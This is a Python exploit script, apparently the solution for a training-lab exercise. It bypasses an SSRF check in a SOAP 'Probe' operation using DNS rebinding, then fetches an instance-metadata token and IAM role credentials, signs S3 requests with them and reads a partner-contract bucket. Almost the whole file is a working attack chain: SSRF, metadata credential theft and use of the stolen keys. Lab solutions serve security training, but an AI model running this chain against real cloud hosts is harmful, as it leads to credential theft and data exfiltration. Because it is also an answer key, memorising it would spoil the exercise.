#!/usr/bin/env python3
"""SOAP-INS-02 · Probe twice: the legacy HookService Probe (SOAP 1.2, listed only under Admin → Integrations health)
resolves the endpoint's name and refuses internal addresses, then the HTTP client resolves the name again. A name
that answers a partner address first and the metadata address second passes the check and reaches the instance
metadata service, with the method and headers the probe asks for: PUT for a token, then the token header for the
role credentials, which read the partner contract from object storage.

Standard library only. Usage:
  python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password '…'
Exit 0 once the academy shows the lab solved; non-zero when a step is refused (the patched build).
"""
from __future__ import annotations

import argparse
import datetime as dt
import hashlib
import hmac
import html
import http.cookiejar
import json
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from xml.etree import ElementTree

LAB = "soap-ins-02-probe-imdsv2"
BUCKET = "nexalink-partner-contracts"
SOAP12 = "http://www.w3.org/2003/05/soap-envelope"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
PW_TEXT = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText"
NS = "urn:nexalink:hooks:diagnostics"
ACTION = "urn:nexalink:hooks:diagnostics#Probe"
PARTNER = "203-0-113-10"                       # an address on the internet the check accepts
METADATA = "169-254-169-254"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Client:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), NoRedirect(),
                                                  urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def request(self, method: str, path: str, body: bytes | None = None, headers: dict | None = None):
        url = path if path.startswith("http") else self.base + path
        req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
        try:
            with self.opener.open(req, timeout=60) as r:
                return r.status, dict(r.headers.items()), r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, dict(exc.headers.items()), exc.read().decode("utf-8", "replace")

    def form(self, path: str, fields: dict):
        return self.request("POST", path, urllib.parse.urlencode(fields, doseq=True).encode(),
                            {"Content-Type": "application/x-www-form-urlencoded"})


def csrf_of(page: str) -> str:
    m = re.search(r'<meta name="csrf-token" content="([^"]+)"', page) or \
        re.search(r'name="csrf_token" value="([^"]+)"', page)
    if not m:
        sys.exit("no CSRF token on the page")
    return html.unescape(m.group(1))


def sign_in(app: Client, user: str, password: str) -> str:
    _s, _h, page = app.request("GET", "/login")
    status, _h, _b = app.form("/login", {"username": user, "password": password, "csrf_token": csrf_of(page)})
    if status not in (302, 303):
        sys.exit(f"sign-in failed: HTTP {status}")
    return csrf_of(app.request("GET", "/")[2])


def api_key(app: Client, csrf: str) -> str:
    """Settings → API keys shows a new key once; at the limit of 10 the old ones are revoked first."""
    for _attempt in range(2):
        status, headers, page = app.form("/settings/api-keys", {"name": "endpoint diagnostics", "csrf_token": csrf})
        if status in (302, 303):
            page = app.request("GET", headers.get("Location", "/settings/api-keys"))[2]
        m = re.search(r'id="new-key">([^<]+)<', page)
        if m:
            return html.unescape(m.group(1)).strip()
        for key_id in re.findall(r'action="/settings/api-keys/(\d+)/revoke"', app.request("GET", "/settings/api-keys")[2]):
            app.form(f"/settings/api-keys/{key_id}/revoke", {"csrf_token": csrf})
    sys.exit("no API key shown")


def sign(method: str, url: str, creds: dict, region: str = "eu-west-2") -> dict:
    """AWS Signature Version 4 for S3 (empty payload)."""
    parts = urllib.parse.urlsplit(url)
    now = dt.datetime.now(dt.timezone.utc)
    amz_date, day = now.strftime("%Y%m%dT%H%M%SZ"), now.strftime("%Y%m%d")
    payload_hash = hashlib.sha256(b"").hexdigest()
    headers = {"host": parts.netloc, "x-amz-content-sha256": payload_hash, "x-amz-date": amz_date}
    if creds.get("Token"):
        headers["x-amz-security-token"] = creds["Token"]
    query = "&".join(f"{urllib.parse.quote(k, safe='-_.~')}={urllib.parse.quote(v, safe='-_.~')}"
                     for k, v in sorted(urllib.parse.parse_qsl(parts.query, keep_blank_values=True)))
    signed = ";".join(sorted(headers))
    canonical = "\n".join([method, parts.path or "/", query, "".join(f"{k}:{headers[k]}\n" for k in sorted(headers)),
                           signed, payload_hash])
    scope = f"{day}/{region}/s3/aws4_request"
    to_sign = "\n".join(["AWS4-HMAC-SHA256", amz_date, scope, hashlib.sha256(canonical.encode()).hexdigest()])
    k = ("AWS4" + creds["SecretAccessKey"]).encode()
    for part in (day, region, "s3", "aws4_request"):
        k = hmac.new(k, part.encode(), hashlib.sha256).digest()
    signature = hmac.new(k, to_sign.encode(), hashlib.sha256).hexdigest()
    out = {name: value for name, value in headers.items() if name != "host"}
    out["Authorization"] = (f"AWS4-HMAC-SHA256 Credential={creds['AccessKeyId']}/{scope}, SignedHeaders={signed}, "
                            f"Signature={signature}")
    return out


def s3_get(app_url: str, path: str, creds: dict):
    url = app_url.rstrip("/") + path
    return Client(app_url).request("GET", url, headers=sign("GET", url, creds))


def newest_key(listing: str) -> str | None:
    items = []
    for el in ElementTree.fromstring(listing).iter():
        if el.tag.rsplit("}", 1)[-1] == "Contents":
            vals = {c.tag.rsplit("}", 1)[-1]: (c.text or "") for c in el}
            items.append((vals.get("LastModified", ""), vals.get("Key", "")))
    return max(items)[1] if items else None


def wait_solved(academy: str, seconds: float = 20) -> bool:
    client = Client(academy)
    deadline = time.time() + seconds
    while time.time() < deadline:
        status, _h, body = client.request("GET", f"/labs/{LAB}/status", headers={"Accept": "application/json"})
        if status == 200 and json.loads(body).get("solved"):
            return True
        time.sleep(1)
    return False


def probe(soap: Client, user: str, key: str, url: str, method: str = "GET", headers: dict | None = None) -> dict:
    hdrs = "".join(f"<h:Header><h:Name>{html.escape(k)}</h:Name><h:Value>{html.escape(v)}</h:Value></h:Header>"
                   for k, v in (headers or {}).items())
    envelope = (f'<?xml version="1.0" encoding="utf-8"?><env:Envelope xmlns:env="{SOAP12}"><env:Header>'
                f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>{html.escape(user)}'
                f'</wsse:Username><wsse:Password Type="{PW_TEXT}">{html.escape(key)}</wsse:Password>'
                f'</wsse:UsernameToken></wsse:Security></env:Header><env:Body><h:Probe xmlns:h="{NS}">'
                f'<h:Url>{html.escape(url)}</h:Url><h:Method>{method}</h:Method>{hdrs}</h:Probe></env:Body>'
                f'</env:Envelope>')
    status, _h, xml = soap.request("POST", "/soap/HookService", envelope.encode(),
                                   {"Content-Type": f'application/soap+xml; charset=utf-8; action="{ACTION}"'})
    out = {"http": status}
    try:
        for el in ElementTree.fromstring(xml).iter():
            name = el.tag.rsplit("}", 1)[-1]
            if el.tag == f"{{{SOAP12}}}Body":     # the envelope's own Body, not the probe's
                continue
            if name in ("StatusCode", "Body", "Text") and name not in out:
                out[name] = "".join(el.itertext())
    except ElementTree.ParseError:
        out["Text"] = xml[:160]
    return out


def rebind(path: str) -> str:
    """A fresh name each time: its first A answer is the partner address, every later one the metadata address."""
    return f"http://{secrets.token_hex(5)}.{PARTNER}.{METADATA}.rebind.oast.test{path}"


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()

    app = Client(args.app)
    csrf = sign_in(app, args.user, args.password)
    key = api_key(app, csrf)
    soap = Client(args.app)                      # a partner's SOAP client: no browser session, a UsernameToken
    print("1. signed in and created an API key for WS-Security")

    page = app.request("GET", "/admin/integrations/health")[2]
    legacy = re.findall(r'href="/soap/(\w+)\?wsdl"', page)
    print("2. Admin → Integrations health lists legacy endpoints:", ", ".join(legacy) or "none")
    _s, _h, wsdl = soap.request("GET", "/soap/HookService?wsdl")
    print("   HookService operations:", ", ".join(sorted(set(re.findall(r'<wsdl:operation name="(\w+)"', wsdl)))),
          "(SOAP 1.2 binding)" if "soap12" in wsdl else "")

    r = probe(soap, args.user, key, "http://169.254.169.254/latest/api/token", "PUT",
              {"X-aws-ec2-metadata-token-ttl-seconds": "21600"})
    print(f"3. probing the metadata address directly: HTTP {r['http']} {r.get('Text', '')}")

    r = probe(soap, args.user, key, rebind("/latest/api/token"), "PUT",
              {"X-aws-ec2-metadata-token-ttl-seconds": "21600"})
    token = (r.get("Body") or "").strip()
    if r["http"] != 200 or r.get("StatusCode") != "200" or not token:
        print(f"4. the rebinding probe for a token was refused: HTTP {r['http']} {r.get('Text', '')}")
        return 1
    print(f"4. checked as {PARTNER.replace('-', '.')}, sent to the metadata service: token {token[:6]}… "
          f"({len(token)} chars)")

    hdr = {"X-aws-ec2-metadata-token": token}
    r = probe(soap, args.user, key, rebind("/latest/meta-data/iam/security-credentials/"), "GET", hdr)
    role = (r.get("Body") or "").strip().splitlines()[0] if r.get("Body") else ""
    if r["http"] != 200 or not role:
        print(f"5. no role listed: HTTP {r['http']} {r.get('Text', '')}")
        return 1
    print(f"5. role: {role}")

    r = probe(soap, args.user, key, rebind(f"/latest/meta-data/iam/security-credentials/{role}"), "GET", hdr)
    try:
        creds = json.loads(r.get("Body") or "")
    except ValueError:
        creds = {}
    if not creds.get("AccessKeyId"):
        print(f"6. no credentials: HTTP {r['http']} {r.get('Text', '')}")
        return 1
    print(f"6. credentials for {role}: {creds['AccessKeyId']}")

    status, _h, listing = s3_get(args.app, f"/storage/{BUCKET}?list-type=2", creds)
    newest = newest_key(listing) if status == 200 else None
    if not newest:
        print(f"7. listing {BUCKET} failed: HTTP {status}")
        return 1
    status, _h, body = s3_get(args.app, f"/storage/{BUCKET}/{urllib.parse.quote(newest)}", creds)
    if status != 200:
        print(f"7. reading {newest} failed: HTTP {status}")
        return 1
    print(f"7. read s3://{BUCKET}/{newest} ({len(body)} bytes): {body.splitlines()[0][:100] if body else ''}")

    if wait_solved(args.academy):
        print("solved")
        return 0
    print("the academy did not record a solve")
    return 1


if __name__ == "__main__":
    sys.exit(main())
